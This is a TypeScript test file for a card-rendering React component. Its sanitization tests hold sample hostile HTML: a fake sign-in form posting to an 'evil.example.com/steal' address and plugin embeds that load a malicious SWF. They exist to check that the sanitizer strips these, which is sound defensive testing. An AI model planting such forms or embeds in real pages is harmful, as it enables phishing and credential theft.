// SPDX-FileCopyrightText: Cyberismo Ltd and contributors
// SPDX-License-Identifier: AGPL-3.0-only

import { fireEvent, render, screen, waitFor } from '@testing-library/react';
import { beforeEach, describe, expect, it, vi } from 'vitest';
import '@testing-library/jest-dom';
import { BrowserRouter } from 'react-router';

vi.mock('@/lib/hooks/theme', () => ({
  useIsDarkMode: vi.fn(() => false),
}));

vi.mock('@/lib/api', () => ({
  useCard: () => ({
    card: {
      key: 'k_1',
      title: 'Card',
      cardType: 'm/cardTypes/t',
      workflowState: 'Draft',
      fields: ['a', 'b'].map((key) => ({
        key: `m/fieldTypes/${key}`,
        value: key.toUpperCase(),
        dataType: 'shortText',
        fieldDisplayName: key,
        fieldDescription: '',
        isCalculated: false,
        isOverridable: false,
        enumValues: [],
      })),
      deniedOperations: { editField: [], transition: [] },
    },
    error: undefined,
  }),
  useCardMutations: () => ({ updateCard: vi.fn(), isUpdating: () => false }),
  useProject: () => ({ project: undefined }),
}));
vi.mock('@/lib/auth', () => ({
  useCan: (action: string) => action === 'cards.write',
  useCanWriteCard: () => true,
}));
vi.mock('@/lib/hooks', async (importOriginal) => ({
  ...(await importOriginal<typeof HooksModule>()),
  useAppDispatch: () => vi.fn(),
  useErrorNotification: () => async (fn: () => Promise<unknown>) => fn(),
}));
import type * as HooksModule from '@/lib/hooks';

vi.mock('mermaid', () => ({
  default: {
    initialize: vi.fn(),
    render: vi.fn().mockResolvedValue({ svg: '<svg id="mock-mermaid"></svg>' }),
  },
}));

import { renderCardHtml } from '@/components/card/renderCardContent';
import type { RenderedParts } from '@cyberismo/model';

const graphWrapper = (id: string) =>
  `<div class="cyberismo-svg-wrapper" data-type="cyberismo-svg-wrapper"><svg id="${id}" viewBox="0 0 10 10"></svg></div>`;

// Card with two graph macros, mimicking asciidoctor output
const CARD_A = `
<div class="sect1">
<h2 id="_context_diagram">Context diagram</h2>
<div class="sectionbody">
${graphWrapper('graph-a1')}
${graphWrapper('graph-a2')}
</div>
</div>`;

// A differently shaped card with one graph macro
const CARD_B = `
<div class="paragraph"><p>Another card</p></div>
${graphWrapper('graph-b1')}`;

// The parts the server sent, as the macros in the HTML refer to them.
const PARTS: RenderedParts = {};

function Content({ html }: { html: string }) {
  return (
    <BrowserRouter>
      <div className="doc">
        {renderCardHtml(html, {
          parts: PARTS,
          macroKey: 'test_card',
          preview: false,
          downloadName: 'Test card',
        })}
      </div>
    </BrowserRouter>
  );
}

describe('renderCardHtml', () => {
  it('renders one set of svg controls per graph wrapper', () => {
    const { container } = render(<Content html={CARD_A} />);

    expect(container.querySelectorAll('svg[id^="graph-"]')).toHaveLength(2);
    expect(container.querySelectorAll('[data-cy="svg-controls"]')).toHaveLength(
      2,
    );
  });

  describe('macro identity', () => {
    const field = (name: string) => {
      const id = name.charCodeAt(0).toString(16).padStart(64, '0');
      PARTS[id] = {
        kind: 'macro',
        macro: 'field',
        options: {
          cardKey: 'k_1',
          field: `m/fieldTypes/${name}`,
          showLabel: false,
          display: 'row',
        },
      };
      return `<cyberismo-part data-part-id="${id}"></cyberismo-part>`;
    };
    const A = field('a');
    const B = field('b');

    // A draft is state in the macro, so a remount on re-render loses it.
    it.each([
      {
        name: 'a macro inserted before the open one',
        before: [A],
        after: [B, A],
        open: 'A',
      },
      {
        name: 'identical macros re-rendered unchanged',
        before: [A, A],
        after: [A, A],
        open: 'A',
        index: 1,
      },
    ])('keeps a draft across $name', ({ before, after, open, index = 0 }) => {
      const { rerender } = render(<Content html={before.join('')} />);
      fireEvent.click(screen.getAllByText(open)[index]);
      fireEvent.change(screen.getByRole('textbox'), {
        target: { value: 'draft' },
      });

      rerender(<Content html={after.join('')} />);

      expect(screen.getByRole('textbox', { name: 'a' })).toHaveValue('draft');
    });
  });

  // Regression: navigating A -> B -> A leaked orphaned control bars because
  // controls were appended imperatively to React-managed DOM nodes.
  it('does not leak controls when content is swapped back and forth', () => {
    const { container, rerender } = render(<Content html={CARD_A} />);
    expect(container.querySelectorAll('[data-cy="svg-controls"]')).toHaveLength(
      2,
    );

    rerender(<Content html={CARD_B} />);
    expect(container.querySelectorAll('[data-cy="svg-controls"]')).toHaveLength(
      1,
    );

    rerender(<Content html={CARD_A} />);
    expect(container.querySelectorAll('[data-cy="svg-controls"]')).toHaveLength(
      2,
    );
    expect(
      container.querySelectorAll('[aria-label="fullscreen"]'),
    ).toHaveLength(2);
  });

  it('renders mermaid blocks with controls', async () => {
    const code = btoa('graph TD; A-->B');
    const html = `<div class="mermaid-block" data-mermaid-code="${code}"></div>`;

    const { container } = render(<Content html={html} />);

    await waitFor(() => {
      expect(container.querySelector('svg#mock-mermaid')).not.toBeNull();
    });
    expect(container.querySelectorAll('[data-cy="svg-controls"]')).toHaveLength(
      1,
    );
  });

  it('wraps tables in a scroll container and keeps their attributes', () => {
    const { container } = render(
      <Content
        html={
          '<table class="tableblock frame-all grid-all stretch">' +
          '<colgroup><col width="50%"><col width="50%"></colgroup>' +
          '<tbody><tr><td>a</td><td>b</td></tr></tbody></table>'
        }
      />,
    );

    const table = container.querySelector('.tablecontainer > table');
    expect(table).toHaveClass('tableblock', 'frame-all', 'grid-all', 'stretch');
    expect(table?.querySelector('col')).toHaveAttribute('width', '50%');
    expect(container.querySelectorAll('.tablecontainer')).toHaveLength(1);
  });

  // Asciidoctor output of a checklist with the role "steps":
  // [.steps]
  // * [x] Done
  // * [ ] Next
  //   ** [ ] Nested
  it('marks checklist items as checked or unchecked, and keeps the role', () => {
    const { container } = render(
      <Content
        html={
          '<div class="ulist checklist steps"><ul class="checklist">' +
          '<li><p><i class="fa fa-check-square-o"></i> Done</p></li>' +
          '<li><p><i class="fa fa-square-o"></i> Next</p>' +
          '<div class="ulist checklist"><ul class="checklist">' +
          '<li><p><i class="fa fa-square-o"></i> Nested</p></li>' +
          '</ul></div></li>' +
          '</ul></div>'
        }
      />,
    );

    const steps = container.querySelector('.ulist.checklist.steps');
    expect(steps).not.toBeNull();
    const items = steps!.querySelectorAll(':scope > ul > li');
    expect(items).toHaveLength(2);
    expect(
      items[0].querySelector(':scope > p > .checklist-marker--checked'),
    ).not.toBeNull();
    expect(
      items[1].querySelector(':scope > p > .checklist-marker--unchecked'),
    ).not.toBeNull();
    expect(container.querySelectorAll('.checklist-marker')).toHaveLength(3);
    expect(container.querySelector('i.fa')).toBeNull();
  });

  // Passthrough blocks put author-written HTML straight into the card, so the
  // sanitizer is the only thing between a card and a fake login box.
  describe('sanitization', () => {
    it('drops forms and their controls but keeps the prose around them', () => {
      const { container } = render(
        <Content
          html={
            '<form action="https://evil.example.com/steal">' +
            '<input value="data"><button>Sign in</button>' +
            '</form><p>Safe</p>'
          }
        />,
      );

      expect(container.querySelector('form')).toBeNull();
      expect(container.querySelector('input')).toBeNull();
      expect(container.querySelector('button')).toBeNull();
      expect(screen.getByText('Safe')).toBeInTheDocument();
    });

    it('drops plugin embeds', () => {
      const { container } = render(
        <Content
          html={
            '<object data="https://evil.example.com/mal.swf"></object>' +
            '<embed src="https://evil.example.com/mal.swf"><p>Safe</p>'
          }
        />,
      );

      expect(container.querySelector('object')).toBeNull();
      expect(container.querySelector('embed')).toBeNull();
      expect(screen.getByText('Safe')).toBeInTheDocument();
    });
  });

  // In-app anchors become react-router <Link>s, so what is asserted here is the
  // path the router ends up on. Anything left to the browser keeps its original
  // href and does not move the location.
  describe('links', () => {
    const link = (href: string) =>
      `<div class="paragraph"><p><a href="${href}">target card</a></p></div>`;

    beforeEach(() => {
      window.history.replaceState({}, '', '/');
    });

    it('routes a root-relative link through the router', () => {
      render(<Content html={link('/cards/csecdev_6wccziw3')} />);

      fireEvent.click(screen.getByText('target card'));

      expect(window.location.pathname).toBe('/cards/csecdev_6wccziw3');
    });

    // A full app URL must reach the Link already stripped to an origin-relative
    // path. Router-side navigation copes with either form, but the origin is
    // what the rendered href — and so hover, copy-link and middle-click — shows.
    it('routes an absolute same-origin link as an origin-relative path', () => {
      const href = `${window.location.origin}/workspaces/csecdev/cards/csecdev_6wccziw3`;
      render(<Content html={link(href)} />);

      const anchor = screen.getByText('target card');
      expect(anchor).toHaveAttribute(
        'href',
        '/workspaces/csecdev/cards/csecdev_6wccziw3',
      );

      fireEvent.click(anchor);

      expect(window.location.pathname).toBe(
        '/workspaces/csecdev/cards/csecdev_6wccziw3',
      );
    });

    it('leaves external links to the browser', () => {
      render(<Content html={link('https://example.com/cards/x')} />);

      const anchor = screen.getByText('target card');

      expect(anchor).toHaveAttribute('href', 'https://example.com/cards/x');
      expect(window.location.pathname).toBe('/');
    });

    it('leaves anchor fragments to the browser', () => {
      render(<Content html={link('#_section_title')} />);

      const anchor = screen.getByText('target card');

      expect(anchor).toHaveAttribute('href', '#_section_title');
      expect(window.location.pathname).toBe('/');
    });
  });
});
